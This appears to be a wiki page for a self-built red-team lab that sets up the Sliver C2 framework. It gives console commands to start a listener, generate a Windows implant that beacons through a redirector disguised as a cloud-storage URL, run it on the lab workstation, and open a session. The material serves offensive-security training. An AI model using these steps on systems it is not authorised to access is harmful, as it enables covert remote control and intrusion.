<!-- markdownlint-disable MD041 MD060 MD033 MD040 -->

# 📡 Sliver C2

> Get an initial Sliver implant back through the redirector and confirm the lab is wired correctly end-to-end.

**On this page:** access the Sliver server · import the redstack C2 profile · start the HTTP listener · generate a Windows implant · deploy on the Windows operator · verify callback flow.

| At a glance |  |
|--|--|
| **Style** | CLI console, multi-operator daemon |
| **Console** | `sliver-client` after SSH-ing into the Sliver host |
| **URI prefix** | `/cloud/storage/objects/` (stripped before forward to Sliver) |
| **Default implant** | Cross-compiled Windows `.exe` |
| **Time to first beacon** | ~3 minutes once you reach this page |
| **Full docs** | [Sliver wiki](https://github.com/BishopFox/sliver/wiki) |

> [!NOTE]
> About Sliver: an open-source C2 framework developed by BishopFox, designed as a modern alternative to Cobalt Strike. Supports HTTP/S, DNS, mTLS, and WireGuard transports. Cross-compiles implants for Windows, Linux, and macOS. CLI-driven through an interactive console with multiplayer support so multiple operators can attach to a shared daemon simultaneously.

---

## Step 1: Access the Sliver Server

Two ways to get a shell (pick one):

| Method | How |
| ------ | --- |
| Via Guacamole | Click **Sliver C2 Server (SSH)** in the Guacamole portal |
| From Windows workstation | Open MobaXterm > **redStack Lab** > **Sliver C2 Server (SSH)** |

> [!NOTE]
> For a CLI-only experience from your host machine, SSH into Guacamole using your AWS key and use it as a jumpbox:
> `ssh -i rs-rsa-key.pem -J admin@<GUAC_PUBLIC_IP> admin@sliver`
> Get the Guacamole IP from `terraform output deployment_info`.

---

## Step 2: Connect to Sliver and Start the Listener

The Sliver daemon runs as a systemd service on boot. Connect with the Sliver client:

```bash
sliver-client
```

**On first login only**, import the pre-built C2 profile. Only needs to be done once per deployment — Sliver persists it in the database:

```
sliver > c2profiles import --file /home/admin/redstack-c2-profile.json --name redstack
```

> [!NOTE]
> The `redstack` C2 profile is pre-generated at boot with the correct `X-Request-ID` token from your Terraform config. Import it once; Sliver stores it across reconnects.

**Start the HTTP listener:**

```
sliver > http --lhost 0.0.0.0 --lport 80
```

This binds a plain HTTP listener on port 80. The implant connects over HTTPS to the redirector; the redirector terminates SSL and forwards plain HTTP internally to Sliver on port 80.

> [!WARNING]
> SSL terminates at the Apache redirector. Sliver receives plain HTTP on port 80 internally. From the target's perspective the callback is encrypted because the URL remains `https://...`.

**Checkpoint:** Sliver HTTP listener running on port 80.

> **[IMAGE PLACEHOLDER]** — Screenshot of the Sliver console after `http --lhost 0.0.0.0 --lport 80` shows the listener confirmation banner and `[*] Starting HTTP listener` line. Confirms the listener is active.

---

## Step 3: Generate the Implant

```
sliver > generate --http https://<YOUR_DOMAIN>/cloud/storage/objects/ --os windows --arch amd64 --format exe --c2profile redstack --save /tmp/implant.exe
```

Replace `<YOUR_DOMAIN>` with your `redirector_domain` value from `terraform.tfvars`, or the redirector's public IP for closed/IP-only environments (`https://<REDIR_PUBLIC_IP>/cloud/storage/objects/`). The `/cloud/storage/objects/` prefix is stripped by the redirector before forwarding to Sliver.

> **[GIF PLACEHOLDER]** — Terminal recording of the `generate` command running, showing the cross-compilation progress and final "implant saved to" line. ~20 seconds.

---

## Step 4: Initial Beacon

Transfer the implant to the Windows workstation. Run from PowerShell on the Windows workstation — the `sliver` hostname resolves via the local hosts file, so no IP is needed:

```powershell
scp admin@sliver:/tmp/implant.exe C:\Users\Administrator\Desktop\implant.exe
```

Authenticate with the lab SSH password when prompted. This does not interrupt your active Sliver console session on the Sliver host.

Execute the implant on the Windows workstation. A new session should appear in the Sliver console within a few seconds.

**Checkpoint:** Sliver implant calling back through redirector.

> **[IMAGE PLACEHOLDER]** — Screenshot of the Sliver console showing the `[*] Session #N` banner for the newly-arrived implant, with the Windows hostname and user displayed. The "first beacon" image.

---

## Step 5: Test the Session

```
sliver > sessions
sliver > use [SESSION_ID]

sliver (SESSION) > whoami
sliver (SESSION) > pwd
```

> [!TIP]
> `sessions -i [SESSION_ID]` lists and interacts with a session in one command.

Verify redirector traffic on the redirector via SSH:

```bash
sudo tail -f /var/log/apache2/redirector-ssl-access.log
```

Look for regular GET/POST requests to `/cloud/storage/objects/...`.

**Checkpoint:** Sliver C2 operational through redirector URI prefix `/cloud/storage/objects/`.

> **[GIF PLACEHOLDER]** — Split-pane recording: Sliver console on the left running `whoami` and `pwd`, redirector log on the right showing matching POST entries. ~15 seconds. Demonstrates the full callback path.

---

## See Also

- [[Apache-Redirector]] — redirector configuration and three-layer security model
- [[Mythic-C2]], [[Havoc-C2]] — equivalent setups for other C2 frameworks
- [[Troubleshooting]] — when callbacks don't arrive
